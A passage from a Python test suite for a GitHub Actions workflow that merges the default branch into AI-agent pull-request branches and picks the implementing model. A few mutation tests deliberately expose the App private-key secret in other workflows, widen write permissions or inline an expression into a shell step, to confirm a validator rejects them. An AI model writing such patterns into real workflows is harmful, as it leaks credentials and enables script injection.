                 "github.event.repository.default_branch": "main", "github.repository": "o/r"}

    def test_an_unconfigured_clone_runs_neither_job_that_reaches_the_environment(self):
        for event in (self.SCHEDULE, self.PUSH_MAIN):
            for client in ("", None):
                ctx = dict(event, **({"vars.AGENT_APP_CLIENT_ID": client} if client is not None else {}))
                with self.subTest(event=event["github.event_name"], client=client):
                    self.assertEqual(self.resync_jobs_run(ctx), (False, False))
                    # Not even if `lanes` were somehow to run and hand over work.
                    self.assertFalse(self.job_runs(self.BASE_DOC["jobs"]["resync"]["if"],
                                                   dict(ctx, **{"needs.lanes.outputs.found": "3"})))

    def test_a_configured_clone_with_no_lane_pull_request_mints_no_token(self):
        ctx = dict(self.SCHEDULE, **{"vars.AGENT_APP_CLIENT_ID": "Iv23liExample",
                                     "needs.lanes.outputs.found": "0"})
        self.assertEqual(self.resync_jobs_run(ctx), (True, False))
        self.assertEqual(self.BASE_DOC["jobs"]["resync"]["steps"][1].get("id"), "app-token")

    def test_a_configured_clone_with_a_lane_pull_request_resyncs(self):
        """The allow case: configured, one lane pull request, a push to the
        default branch — both jobs run; a push to another branch runs neither."""
        ctx = dict(self.PUSH_MAIN, **{"vars.AGENT_APP_CLIENT_ID": "Iv23liExample",
                                      "needs.lanes.outputs.found": "1"})
        self.assertEqual(self.resync_jobs_run(ctx), (True, True))
        self.assertEqual(self.resync_jobs_run(dict(ctx, **{"github.ref": "refs/heads/feature"})), (False, False))

    def test_the_lanes_step_counts_by_resyncs_filter(self):
        prs = self.pr_json((1, "agent/issue-1-10"), (2, "agent/issue-2-20", "main", True),
                           (3, "feature/x"), (4, "agent/issue-4-40", "release"))
        for answer, want in ((prs, "1"), (self.pr_json((2, "agent/issue-2-20", "main", True)), "0"), ("[]", "0")):
            with self.subTest(want=want), tempfile.TemporaryDirectory() as tmp:
                result, out = self.run_step(tmp, "lanes", {"FAKE_PRS_JSON": answer})
                self.assertEqual(result.returncode, 0, result.stderr)
                self.assertEqual(out.get("found"), want)
                if want == "0":
                    self.assertIn("no token is minted", result.stdout)
        with tempfile.TemporaryDirectory() as tmp:
            result, out = self.run_step(tmp, "lanes", {"FAKE_PRS_JSON": prs, "FAKE_REPO_FAIL": "1"})
            self.assertNotEqual(result.returncode, 0)
            self.assertNotIn("found", out)
        with tempfile.TemporaryDirectory() as tmp:
            result, out = self.run_step(tmp, "lanes", {"FAKE_PRS": "not a number"})
            self.assertNotEqual(result.returncode, 0)
            self.assertNotIn("found", out)

    def test_a_third_workflow_granting_contents_write_or_actions_is_rejected(self):
        doc = yaml.safe_load(GATE.read_text())

        def grants(d):
            d["jobs"]["harness"]["permissions"] = {"contents": "write"}

        def writes_actions(d):
            d["jobs"]["harness"]["permissions"] = {"contents": "read", "actions": "write"}

        self.assert_resync_fails_with(grants, "no job's own token writes contents in any workflow", path=GATE, base=doc)
        self.assert_resync_fails_with(writes_actions, "no workflow writes the actions scope", path=GATE, base=doc)

    def test_a_project_workflow_reading_actions_remains_allowed(self):
        """#48: a project's own workflow polling a sibling run's status holds
        `actions: read`; reading run metadata dispatches nothing."""
        for grant in ({"contents": "read", "actions": "read"}, "read-all"):
            with self.subTest(grant=grant):
                doc = {"name": "llm-eval", "on": {"workflow_dispatch": None}, "permissions": {},
                       "jobs": {"eval": {"runs-on": "ubuntu-latest", "permissions": grant,
                                         "steps": [{"run": "true"}]}}}
                status, output = evaluate_with_workflow("llm-eval.yml", yaml.safe_dump(doc))
                self.assertEqual(status, 0, "\n".join(ln for ln in output.splitlines() if "FAIL" in ln))

    def test_a_project_workflow_writing_actions_is_rejected(self):
        """…whichever extension it has: GitHub runs a `.yaml` workflow too."""
        doc = {"name": "llm-eval", "on": {"workflow_dispatch": None}, "permissions": {},
               "jobs": {"eval": {"runs-on": "ubuntu-latest", "permissions": {"actions": "write"},
                                 "steps": [{"run": "true"}]}}}
        for name in ("llm-eval.yml", "release.yaml"):
            with self.subTest(name=name):
                status, output = evaluate_with_workflow(name, yaml.safe_dump(doc))
                self.assertNotEqual(status, 0)
                self.assertTrue(any("no workflow writes the actions scope" in ln
                                    for ln in output.splitlines() if "FAIL" in ln), output.splitlines()[-1])

    def test_a_third_workflow_naming_the_app_key_is_rejected(self):
        doc = yaml.safe_load(GATE.read_text())

        def names(d):
            d["jobs"]["harness"]["steps"][-1].setdefault("env", {})["K"] = "${{ secrets.AGENT_APP_PRIVATE_KEY }}"

        def job_env(d):
            d["jobs"]["harness"]["env"] = {"K": "${{ secrets.AGENT_APP_PRIVATE_KEY }}"}

        def workflow_env(d):
            d["env"] = {"K": "${{ secrets.AGENT_APP_PRIVATE_KEY }}"}

        for mutate in (names, job_env, workflow_env):
            with self.subTest(mutation=mutate.__name__):
                self.assert_resync_fails_with(mutate, "the App secrets are named in publish's and resync's token steps",
                                              path=GATE, base=doc)

    # --- the checked-in steps, run ------------------------------------------
    FAKE_GH = """#!/usr/bin/env python3
import os, subprocess, sys
log = os.environ["FAKE_GH_LOG"]
with open(log, "a") as fh:
    fh.write(" ".join(sys.argv[1:]) + "\\n")
args = sys.argv[1:]
def jq(answer):
    # The step's own --jq, run by jq on the raw answer, as gh runs it.
    sys.stdout.write(subprocess.run(["jq", "-r", args[args.index("--jq") + 1]], input=answer,
                                    capture_output=True, text=True, check=True).stdout)
if args[:2] == ["pr", "list"] and "FAKE_PRS" in os.environ:
    sys.stdout.write(os.environ["FAKE_PRS"])
elif args[:2] == ["pr", "list"]:
    jq(os.environ["FAKE_PRS_JSON"])
elif args[:2] == ["run", "list"]:
    if os.environ.get("FAKE_RUNS_FAIL"):
        sys.exit("fake gh: HTTP 403")
    jq(os.environ.get("FAKE_RUNS_JSON", "[]"))
elif args[:2] == ["repo", "view"]:
    # The repository's own answer, which every trigger can read; a schedule
    # carries no event repository to read it from.
    if os.environ.get("FAKE_REPO_FAIL"):
        sys.exit("fake gh: HTTP 502")
    jq(os.environ.get("FAKE_REPO_JSON", '{"defaultBranchRef": {"name": "main"}}'))
elif args[:1] == ["api"]:
    sys.stdout.write(os.environ.get("FAKE_SEEN", ""))
elif args[:2] == ["pr", "comment"]:
    body = open(args[args.index("--body-file") + 1]).read()
    with open(log + ".body", "a") as fh:
        fh.write(body)
else:
    sys.exit("fake gh: unexpected %s" % args)
"""

    def git(self, cwd, *args):
        env = dict(os.environ, GIT_AUTHOR_NAME="t", GIT_AUTHOR_EMAIL="t@t",
                   GIT_COMMITTER_NAME="t", GIT_COMMITTER_EMAIL="t@t")
        return subprocess.run(["git", "-C", str(cwd)] + list(args), env=env, check=True,
                              capture_output=True, text=True).stdout.strip()

    @staticmethod
    def pr_json(*prs):
        """The `gh pr list --json` answer: (number, head[, base[, fork]])."""
        return json.dumps([{"number": p[0], "headRefName": p[1],
                            "baseRefName": p[2] if len(p) > 2 else "main",
                            "isCrossRepository": p[3] if len(p) > 3 else False} for p in prs])

    # What the step's URL rewrite points at, outside a runner: the App token's
    # authenticated base becomes a local directory, so the clone's
    # https://github.com/o/r.git remote is reachable only through the step's
    # own GIT_CONFIG_* environment (GIT_ALLOW_PROTOCOL refuses https).
    APP_BASE = "https://x-access-token:${{ steps.app-token.outputs.token }}@github.com/"

    def scratch(self, tmp, workflow=False, lane_github=False):
        """origin with main and three lane branches, then main moved on —
        changing a workflow file as well when asked, or with the first lane
        branch changing a file under .github/ itself."""
        origin, work = Path(tmp) / "gh/o/r.git", Path(tmp) / "work"
        origin.parent.mkdir(parents=True)
        subprocess.run(["git", "init", "-q", "--bare", "-b", "main", str(origin)], check=True)
        subprocess.run(["git", "clone", "-q", str(origin), str(work)], check=True, capture_output=True)
        self.git(work, "checkout", "-q", "-b", "main")
        (work / "a.txt").write_text("a\n")
        (work / "b.txt").write_text("b\n")
        self.git(work, "add", "-A")
        self.git(work, "commit", "-qm", "base")
        self.git(work, "push", "-q", "origin", "main")
        for branch, name, text in (("agent/issue-1-10", "b.txt", "b, lot\n"),
                                   ("agent/issue-2-20", "a.txt", "a, lot\n")):
            self.git(work, "checkout", "-q", "-b", branch, "main")
            (work / name).write_text(text)
            if lane_github and branch == "agent/issue-1-10":
                (work / ".github").mkdir()
                (work / ".github/lane.txt").write_text("lane\n")
                self.git(work, "add", "-A")
            self.git(work, "commit", "-qam", branch)
            self.git(work, "push", "-q", "origin", branch)
        self.git(work, "checkout", "-q", "main")
        (work / "a.txt").write_text("a, main\n")
        if workflow:
            (work / ".github/workflows").mkdir(parents=True)
            (work / ".github/workflows/x.yml").write_text("name: x\n")
            self.git(work, "add", "-A")
        self.git(work, "commit", "-qam", "main moves on")
        self.git(work, "push", "-q", "origin", "main")
        self.git(work, "checkout", "-q", "-b", "agent/issue-3-30")
        self.git(work, "push", "-q", "origin", "agent/issue-3-30")
        self.git(work, "checkout", "-q", "main")
        self.git(work, "remote", "set-url", "origin", "https://github.com/o/r.git")
        return origin, work

    def run_step(self, tmp, job, env, run=None, step_env=None):
        bindir = Path(tmp) / "bin"
        bindir.mkdir(exist_ok=True)
        (bindir / "gh").write_text(self.FAKE_GH)
        (bindir / "gh").chmod(0o755)
        output = Path(tmp) / ("%s.out" % job)
        output.write_text("")
        st = self.BASE_DOC["jobs"][job]["steps"][-1]
        full = {"PATH": "%s:%s" % (bindir, os.environ["PATH"]), "GITHUB_OUTPUT": str(output),
                "RUNNER_TEMP": tmp, "FAKE_GH_LOG": str(Path(tmp) / "gh.log"),
                "GITHUB_STEP_SUMMARY": str(Path(tmp) / "summary.md"),
                "HOME": tmp, "GH_REPO": "o/r", "GIT_ALLOW_PROTOCOL": "file",
                "GIT_CONFIG_NOSYSTEM": "1", "GIT_TERMINAL_PROMPT": "0"}
        for k, v in ((st.get("env") or {}) if step_env is None else step_env).items():
            v = str(v).replace(self.APP_BASE, (Path(tmp) / "gh").resolve().as_uri() + "/")
            if "${{" not in v:
                full[k] = v
        full.update(env)
        result = subprocess.run(["bash", "--noprofile", "--norc", "-eo", "pipefail", "-c", run or st["run"]],
                                cwd=env.get("CWD", tmp), env=full, capture_output=True, text=True, timeout=HANG_TIMEOUT)
        outputs = dict(ln.split("=", 1) for ln in output.read_text().splitlines() if "=" in ln)
        return result, outputs

    def test_the_merge_step_follows_the_default_branch_by_name(self):
        """A repository whose default branch is `trunk`: its lane pull
        requests are merged and named after it, and one into a branch called
        `main` is not the default branch's and is left alone."""
        with tempfile.TemporaryDirectory() as tmp:
            origin, work = self.scratch(tmp)
            main = self.git(work, "rev-parse", "main")
            before = self.git(origin, "rev-parse", "agent/issue-1-10")
            prs = self.pr_json((1, "agent/issue-1-10", "trunk"), (3, "agent/issue-3-30", "main"))
            result, out = self.run_step(tmp, "resync", {"CWD": str(work), "MAIN": main, "FAKE_PRS_JSON": prs,
                                                        "FAKE_REPO_JSON": TRUNK})
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertIn("pr list --state open --base trunk", (Path(tmp) / "gh.log").read_text())
            self.assertNotIn("#3:", result.stdout)
            self.assertEqual(out.get("pushed"), "agent/issue-1-10")
            merged = self.git(origin, "rev-parse", "agent/issue-1-10")
            self.assertEqual(self.git(origin, "log", "-1", "--format=%P", merged).split(), [before, main])
            self.assertEqual(self.git(origin, "log", "-1", "--format=%s", merged),
                             "Merge trunk into agent/issue-1-10")

    def test_the_merge_step_merges_clean_branches_and_pushes_nothing_on_a_conflict(self):
        with tempfile.TemporaryDirectory() as tmp:
            origin, work = self.scratch(tmp)
            main = self.git(work, "rev-parse", "main")
            before = {b: self.git(origin, "rev-parse", b) for b in
                      ("agent/issue-1-10", "agent/issue-2-20", "agent/issue-3-30")}
            prs = self.pr_json((1, "agent/issue-1-10"), (2, "agent/issue-2-20"), (3, "agent/issue-3-30"),
                               (5, "agent/issue-5-50", "main", True), (6, "feat/x"),
                               (7, "agent/issue-7-70", "dev"), (8, "agent/issue-8-80x"))
            result, out = self.run_step(tmp, "resync", {"CWD": str(work), "MAIN": main, "FAKE_PRS_JSON": prs})
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertIn("pr list --state open --base main", (Path(tmp) / "gh.log").read_text())
            for skipped in ("#5:", "#6:", "#7:", "#8:"):
                self.assertNotIn(skipped, result.stdout)
            self.assertEqual(out.get("pushed"), "agent/issue-1-10")
            self.assertEqual(out.get("conflicted"), "2:%s" % before["agent/issue-2-20"])
            merged = self.git(origin, "rev-parse", "agent/issue-1-10")
            self.assertEqual(self.git(origin, "log", "-1", "--format=%P", merged).split(),
                             [before["agent/issue-1-10"], main])
            self.assertEqual(self.git(origin, "show", "%s:a.txt" % merged), "a, main")
            self.assertEqual(self.git(origin, "show", "%s:b.txt" % merged), "b, lot")
            self.assertEqual(self.git(origin, "log", "-1", "--format=%an", merged), "github-actions[bot]")
            self.assertEqual(self.git(origin, "rev-parse", "agent/issue-2-20"), before["agent/issue-2-20"])
            self.assertEqual(self.git(origin, "rev-parse", "agent/issue-3-30"), before["agent/issue-3-30"])
            # A second push to main finds the merged branch up to date.
            result, out = self.run_step(tmp, "resync", {"CWD": str(work), "MAIN": main,
                                                        "FAKE_PRS_JSON": self.pr_json((1, "agent/issue-1-10"))})
            self.assertEqual((result.returncode, out.get("pushed")), (0, ""), result.stderr)

    def test_the_merge_step_leaves_a_branch_whose_gate_is_running_on_its_head(self):
        with tempfile.TemporaryDirectory() as tmp:
            origin, work = self.scratch(tmp)
            main = self.git(work, "rev-parse", "main")
            head = self.git(origin, "rev-parse", "agent/issue-1-10")
            prs = self.pr_json((1, "agent/issue-1-10"))
            running = json.dumps([{"headSha": head, "status": "in_progress"},
                                  {"headSha": "f" * 40, "status": "completed"}])
            env = {"CWD": str(work), "MAIN": main, "FAKE_PRS_JSON": prs, "FAKE_RUNS_JSON": running}
            result, out = self.run_step(tmp, "resync", env)
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertEqual(out.get("pushed"), "")
            self.assertIn("#1: the gate is still running on agent/issue-1-10 (%s)" % head, result.stdout)
            self.assertEqual(self.git(origin, "rev-parse", "agent/issue-1-10"), head)
            # Every event's run on the branch: the pull request's own, which
            # the App's push starts, not only a dispatched one.
            self.assertIn("run list --workflow gate.yml --branch agent/issue-1-10 --limit 20",
                          (Path(tmp) / "gh.log").read_text())
            # Queued is running too: only `completed` lets the merge through.
            result, out = self.run_step(tmp, "resync", dict(env, FAKE_RUNS_JSON=json.dumps(
                [{"headSha": head, "status": "queued"}])))
            self.assertEqual((result.returncode, out.get("pushed")), (0, ""), result.stderr)
            # The mutant this test exists for: without the skip the branch is merged.
            run = self.BASE_DOC["jobs"]["resync"]["steps"][-1]["run"]
            mutant = run.replace('if [ "$running" != "0" ]; then', "if false; then", 1)
            self.assertNotEqual(mutant, run)
            result, out = self.run_step(tmp, "resync", env, run=mutant)
            self.assertEqual((result.returncode, out.get("pushed")), (0, "agent/issue-1-10"), result.stderr)

    def test_the_merge_step_merges_a_branch_whose_gate_finished_on_its_head(self):
        with tempfile.TemporaryDirectory() as tmp:
            origin, work = self.scratch(tmp)
            main = self.git(work, "rev-parse", "main")
            head = self.git(origin, "rev-parse", "agent/issue-1-10")
            # Finished on this head; still running on an older one, which a
            # merge does not touch.
            runs = json.dumps([{"headSha": head, "status": "completed"},
                               {"headSha": "e" * 40, "status": "in_progress"}])
            result, out = self.run_step(tmp, "resync", {"CWD": str(work), "MAIN": main, "FAKE_RUNS_JSON": runs,
                                                        "FAKE_PRS_JSON": self.pr_json((1, "agent/issue-1-10"))})
            self.assertEqual((result.returncode, out.get("pushed")), (0, "agent/issue-1-10"), result.stderr)
            self.assertNotEqual(self.git(origin, "rev-parse", "agent/issue-1-10"), head)

    def test_the_merge_step_pushes_nothing_when_the_gate_cannot_be_read(self):
        for broken, said in (("FAKE_RUNS_FAIL", "the gate runs on agent/issue-1-10 could not be read"),):
            with self.subTest(broken=broken), tempfile.TemporaryDirectory() as tmp:
                origin, work = self.scratch(tmp)
                main = self.git(work, "rev-parse", "main")
                head = self.git(origin, "rev-parse", "agent/issue-1-10")
                result, out = self.run_step(tmp, "resync", {"CWD": str(work), "MAIN": main, broken: "1",
                                                            "FAKE_PRS_JSON": self.pr_json((1, "agent/issue-1-10"))})
                self.assertEqual(result.returncode, 1)
                self.assertIn("#1: " + said, result.stderr)
                self.assertEqual(out.get("pushed"), "")
                self.assertEqual(self.git(origin, "rev-parse", "agent/issue-1-10"), head)

    def test_the_merge_step_takes_ten_and_names_the_rest(self):
        with tempfile.TemporaryDirectory() as tmp:
            _, work = self.scratch(tmp)
            main = self.git(work, "rev-parse", "main")
            prs = self.pr_json(*[(n, "agent/issue-3-30") for n in range(100, 111)])
            result, out = self.run_step(tmp, "resync", {"CWD": str(work), "MAIN": main, "FAKE_PRS_JSON": prs})
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertEqual(result.stdout.count("already contains main"), 10)
            self.assertIn("#110: skipped, over the cap of 10", result.stdout)

    def test_the_merge_step_pushes_a_merge_that_brings_the_default_branchs_workflow_change(self):
        """A downstream failure: the default branch changed a workflow
        file, and the merge that carries it to a lane branch is now pushed."""
        with tempfile.TemporaryDirectory() as tmp:
            origin, work = self.scratch(tmp, workflow=True)
            main = self.git(work, "rev-parse", "main")
            prs = self.pr_json((1, "agent/issue-1-10"))
            result, out = self.run_step(tmp, "resync", {"CWD": str(work), "MAIN": main, "FAKE_PRS_JSON": prs})
            self.assertEqual((result.returncode, out.get("pushed"), out.get("github")),
                             (0, "agent/issue-1-10", ""), result.stderr)
            merged = self.git(origin, "rev-parse", "agent/issue-1-10")
            self.assertEqual(self.git(origin, "show", "%s:.github/workflows/x.yml" % merged), "name: x")

    def test_the_merge_step_pushes_no_merge_whose_github_tree_differs_from_the_default_branchs(self):
        with tempfile.TemporaryDirectory() as tmp:
            origin, work = self.scratch(tmp, workflow=True, lane_github=True)
            main = self.git(work, "rev-parse", "main")
            before = self.git(origin, "rev-parse", "agent/issue-1-10")
            prs = self.pr_json((1, "agent/issue-1-10"), (2, "agent/issue-2-20"))
            env = {"CWD": str(work), "MAIN": main, "FAKE_PRS_JSON": prs}
            result, out = self.run_step(tmp, "resync", env)
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertEqual(out.get("pushed"), "")
            self.assertEqual(out.get("github"), "1:%s" % before)
            self.assertTrue(out.get("conflicted", "").startswith("2:"))
            self.assertEqual(self.git(origin, "rev-parse", "agent/issue-1-10"), before)
            self.assertIn("Not re-synced because the merge's .github/ would differ from main's "
                          "(pull request:head): 1:%s" % before, (Path(tmp) / "summary.md").read_text())
            # The mutant this test exists for: a guard narrowed to
            # .github/workflows lets the branch's own .github/ change through.
            run = self.BASE_DOC["jobs"]["resync"]["steps"][-1]["run"]
            mutant = run.replace('"$tree" -- .github/; then', '"$tree" -- .github/workflows; then', 1)
            self.assertNotEqual(mutant, run)
            result, out = self.run_step(tmp, "resync", dict(env, FAKE_PRS_JSON=self.pr_json((1, "agent/issue-1-10"))),
                                        run=mutant)
            self.assertEqual((result.returncode, out.get("pushed")), (0, "agent/issue-1-10"), result.stderr)

    def test_the_merge_step_reaches_the_remote_only_through_its_own_credential(self):
        """Without the step's URL rewrite nothing answers for github.com: the
        fetch fails, nothing is pushed, and the run fails loudly."""
        with tempfile.TemporaryDirectory() as tmp:
            origin, work = self.scratch(tmp)
            main = self.git(work, "rev-parse", "main")
            before = self.git(origin, "rev-parse", "agent/issue-1-10")
            bare = {k: v for k, v in self.BASE_DOC["jobs"]["resync"]["steps"][-1]["env"].items()
                    if not k.startswith("GIT_CONFIG_")}
            result, out = self.run_step(tmp, "resync", {"CWD": str(work), "MAIN": main,
                                                        "FAKE_PRS_JSON": self.pr_json((1, "agent/issue-1-10"))},
                                        step_env=bare)
            self.assertEqual((result.returncode, out.get("pushed")), (1, ""), result.stderr)
            self.assertIn("#1: agent/issue-1-10 could not be fetched", result.stderr)
            self.assertEqual(self.git(origin, "rev-parse", "agent/issue-1-10"), before)

    def test_the_merge_step_refuses_a_name_that_is_not_a_lane_branch_and_runs_on(self):
        with tempfile.TemporaryDirectory() as tmp:
            origin, work = self.scratch(tmp)
            main = self.git(work, "rev-parse", "main")
            # Past the filter, as gh would print it: the shell's own re-read is
            # what must refuse the name.
            prs = "0 9 main\n1 1 agent/issue-1-10\n"
            result, out = self.run_step(tmp, "resync", {"CWD": str(work), "MAIN": main, "FAKE_PRS": prs})
            self.assertEqual(result.returncode, 1)
            self.assertIn("not a lane branch", result.stderr)
            self.assertEqual(out.get("pushed"), "agent/issue-1-10")
            self.assertEqual(self.git(origin, "rev-parse", "main"), main)

    def test_the_merge_step_reads_the_default_branch_on_a_schedule(self):
        """A schedule's event carries no repository, so a default branch read
        from it is empty — and `--base ""` lists nothing, merging nothing
        while the run reports success. Read from the repository instead, the
        sweep still merges. The step's environment is passed whole, every
        expression dropped, as a schedule-shaped context leaves it."""
        with tempfile.TemporaryDirectory() as tmp:
            origin, work = self.scratch(tmp)
            main = self.git(work, "rev-parse", "main")
            before = self.git(origin, "rev-parse", "agent/issue-1-10")
            result, out = self.run_step(tmp, "resync", {"CWD": str(work), "MAIN": main,
                                                        "FAKE_PRS_JSON": self.pr_json((1, "agent/issue-1-10"))})
            self.assertEqual((result.returncode, out.get("pushed")), (0, "agent/issue-1-10"), result.stderr)
            log = (Path(tmp) / "gh.log").read_text()
            self.assertIn("repo view o/r --json defaultBranchRef", log)
            self.assertIn("pr list --state open --base main", log)
            merged = self.git(origin, "rev-parse", "agent/issue-1-10")
            self.assertEqual(self.git(origin, "log", "-1", "--format=%P", merged).split(), [before, main])

    def test_the_merge_step_refuses_a_default_branch_it_cannot_read(self):
        """No answer, a failed read or a null branch is never read as a
        branch: the run fails before listing a pull request, and nothing is
        pushed."""
        for broken in ({"FAKE_REPO_FAIL": "1"}, {"FAKE_REPO_JSON": '{"defaultBranchRef": null}'},
                       {"FAKE_REPO_JSON": '{"defaultBranchRef": {"name": ""}}'}):
            with self.subTest(**broken), tempfile.TemporaryDirectory() as tmp:
                origin, work = self.scratch(tmp)
                main = self.git(work, "rev-parse", "main")
                before = self.git(origin, "rev-parse", "agent/issue-1-10")
                result, out = self.run_step(tmp, "resync", {"CWD": str(work), "MAIN": main, **broken,
                                                            "FAKE_PRS_JSON": self.pr_json((1, "agent/issue-1-10"))})
                self.assertEqual(result.returncode, 1, result.stdout)
                self.assertIn("refused: the default branch could not be read", result.stderr)
                self.assertNotIn("pr list", (Path(tmp) / "gh.log").read_text())
                self.assertEqual(out.get("pushed"), None)
                self.assertEqual(self.git(origin, "rev-parse", "agent/issue-1-10"), before)

    def test_the_conflict_step_names_the_default_branch_on_a_schedule(self):
        head = "d" * 40
        with tempfile.TemporaryDirectory() as tmp:
            result, _ = self.run_step(tmp, "conflicts", {"CONFLICTED": "7:%s" % head, "MAIN": "b" * 40,
                                                         "FAKE_REPO_JSON": TRUNK})
            self.assertEqual(result.returncode, 0, result.stderr)
            body = (Path(tmp) / "gh.log.body").read_text()
            self.assertIn("`trunk` (`%s`) no longer merges cleanly" % ("b" * 40), body)
        with tempfile.TemporaryDirectory() as tmp:
            result, _ = self.run_step(tmp, "conflicts", {"CONFLICTED": "7:%s" % head, "MAIN": "b" * 40,
                                                         "FAKE_REPO_FAIL": "1"})
            self.assertEqual(result.returncode, 1)
            self.assertNotIn("pr comment", (Path(tmp) / "gh.log").read_text())

    def test_the_conflict_step_says_a_github_difference_under_its_own_marker(self):
        head = "c" * 40
        with tempfile.TemporaryDirectory() as tmp:
            result, _ = self.run_step(tmp, "conflicts", {"DIVERGED": "8:%s" % head, "MAIN": "b" * 40})
            self.assertEqual(result.returncode, 0, result.stderr)
            body = (Path(tmp) / "gh.log.body").read_text()
            self.assertTrue(body.startswith("<!-- agent-resync:github:%s -->" % head))
            self.assertIn("would leave its `.github/` different from `main`'s", body)
            self.assertIn("a human merges `main` into it", body)

    def test_the_conflict_step_comments_once_per_head(self):
        head = "a" * 40
        with tempfile.TemporaryDirectory() as tmp:
            env = {"CONFLICTED": "7:%s" % head, "MAIN": "b" * 40}
            result, _ = self.run_step(tmp, "conflicts", env)
            self.assertEqual(result.returncode, 0, result.stderr)
            body = (Path(tmp) / "gh.log.body").read_text()
            self.assertTrue(body.startswith("<!-- agent-resync:conflict:%s -->" % head))
            self.assertIn("re-applies `agent:go`", body)
            self.assertIn("pr comment 7 --body-file", (Path(tmp) / "gh.log").read_text())
        with tempfile.TemporaryDirectory() as tmp:
            result, _ = self.run_step(tmp, "conflicts", dict(env, FAKE_SEEN="123\n"))
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertNotIn("pr comment", (Path(tmp) / "gh.log").read_text())
        with tempfile.TemporaryDirectory() as tmp:
            result, _ = self.run_step(tmp, "conflicts", {"CONFLICTED": "7:main"})
            self.assertEqual(result.returncode, 1)
            self.assertFalse((Path(tmp) / "gh.log").exists() and "pr comment" in (Path(tmp) / "gh.log").read_text())


class ImplementerChoice(Checker):
    """route's `implementer` step: an issue owing a RED run is
    implemented by the review model at xhigh, every other by the dev model at
    high, decided by `reproduction` alone, before the pick that probes it."""

    def run_implementer(self, workflow, reproduction):
        """route's `implementer` step, executed with route's env: its outputs."""
        st = step(workflow, "route", "implementer")
        route_env = {k: str(v) for k, v in (workflow["jobs"]["route"].get("env") or {}).items()}
        with tempfile.TemporaryDirectory() as tmp:
            output = Path(tmp) / "output"
            env = {**route_env, "PATH": os.defpath, "GITHUB_OUTPUT": str(output), "REPRODUCTION": reproduction}
            result = run_bash(st["run"], tmp, env)
            self.assertEqual(result.returncode, 0, result.stderr)
            return dict(ln.split("=", 1) for ln in output.read_text().splitlines())

    def test_the_implementer_is_the_review_model_exactly_when_a_red_run_is_owed(self):
        """A downstream-project issue: the dev model never wrote the RED run,
        twice. Reproduction moves the implementer to the review model at
        xhigh; nothing else moves it."""
        route_env = BASE["jobs"]["route"]["env"]
        self.assertEqual(self.run_implementer(BASE, "true"),
                         {"model": route_env["AGENT_REVIEW_MODEL"], "effort": "xhigh"})
        for value in ("false", "", "True", "yes", " true"):
            with self.subTest(reproduction=value):
                self.assertEqual(self.run_implementer(BASE, value),
                                 {"model": route_env["AGENT_DEV_MODEL"], "effort": "high"})

    def test_the_implementer_follows_route_s_models_rather_than_a_literal(self):
        """The step reads route's two pins: moving one moves the choice, and
        the suite still holds the pair to the role (the allow case)."""
        workflow = copy.deepcopy(BASE)
        workflow["jobs"]["route"]["env"]["AGENT_REVIEW_MODEL"] = "claude-opus-9-9"
        self.assertEqual(self.run_implementer(workflow, "true"), {"model": "claude-opus-9-9", "effort": "xhigh"})

    def test_the_implementer_choice_moved_or_widened_is_rejected(self):
        def run_edit(old, new):
            def mutate(w):
                st = step(w, "route", "implementer")
                self.assertIn(old, st["run"])
                st["run"] = st["run"].replace(old, new, 1)
            mutate.__name__ = "%r -> %r" % (old, new)
            return mutate

        def after_pick(w):
            st = w["jobs"]["route"]["steps"]
            impl = st.pop(next(i for i, s in enumerate(st) if s.get("id") == "implementer"))
            st.insert(next(i for i, s in enumerate(st) if s.get("id") == "pick") + 1, impl)

        def other_input(w):
            step(w, "route", "implementer")["env"]["ISSUE_LABELS"] = "${{ toJSON(github.event.issue.labels.*.name) }}"

        def inline_input(w):
            st = step(w, "route", "implementer")
            st["run"] = st["run"].replace('"$REPRODUCTION" = "true"',
                                          '"${{ steps.select.outputs.runtime }}$REPRODUCTION" = "true"', 1)

        def skippable(w):
            step(w, "route", "implementer")["continue-on-error"] = True

        def only_on_tokens(w):
            step(w, "route", "implementer")["if"] = ("steps.configured.outputs.ready == 'true' && "
                                                     "steps.configured.outputs.auth == 'token'")

        def output_swapped(w):
            w["jobs"]["route"]["outputs"]["implementer_model"] = "${{ steps.implementer.outputs.effort }}"

        def literal_model(w):
            st = step(w, "route", "implementer")
            st["run"] = st["run"].replace("model=$AGENT_REVIEW_MODEL", "model=claude-opus-5-5", 1)

        def agent_effort_literal(w):
            st = claude_step(w, "agent")
            st["with"]["claude_args"] = st["with"]["claude_args"].replace(
                "--effort ${{ needs.route.outputs.implementer_effort }}", "--effort xhigh")

        def agent_model_literal(w):
            st = claude_step(w, "agent")
            st["with"]["claude_args"] = st["with"]["claude_args"].replace(
                "--model ${{ needs.route.outputs.implementer_model }}", "--model claude-sonnet-5-5")

        # The literal the pick used to carry: right on most runs, and wrong on
        # exactly the runs that owe a reproduction, whose model it never probes.
        def pick_literal(w):
            step(w, "route", "pick")["env"]["AGENT_DEV_MODEL"] = "claude-sonnet-5-5"

        def pick_route_env(w):
            del step(w, "route", "pick")["env"]["AGENT_DEV_MODEL"]

        self.cases(((run_edit("model=$AGENT_DEV_MODEL", "model=$AGENT_REVIEW_MODEL"),
                     "an issue owing no RED run is implemented by the dev model"),
                    (run_edit("model=$AGENT_REVIEW_MODEL", "model=$AGENT_DEV_MODEL"),
                     "an issue owing a RED run is implemented by the review model"),
                    (run_edit("effort=xhigh", "effort=high"),
                     "an issue owing a RED run is implemented by the review model"),
                    (run_edit("effort=high", "effort=xhigh"),
                     "an issue owing no RED run is implemented by the dev model"),
                    (run_edit("effort=xhigh", "effort=max"), "one of exactly two (model, effort) pairs"),
                    (run_edit('"$REPRODUCTION" = "true"', '"$REPRODUCTION" != "false"'),
                     "only `reproduction=true` exactly moves the implementer off the dev model"),
                    (run_edit('echo "effort=$effort" >> "$GITHUB_OUTPUT"', ""),
                     "an issue owing no RED run is implemented by the dev model"),
                    (after_pick, "route runs select, configured, plan, contract, gate, implementer and pick"),
                    (other_input, "driven by the contract's `reproduction` alone"),
                    (inline_input, "driven by the contract's `reproduction` alone"),
                    (skippable, "a failure stops route"),
                    (only_on_tokens, "chosen on every ready run"),
                    (output_swapped, "route outputs the implementer step's model and effort"),
                    (literal_model, "names its models through route's env, never a literal"),
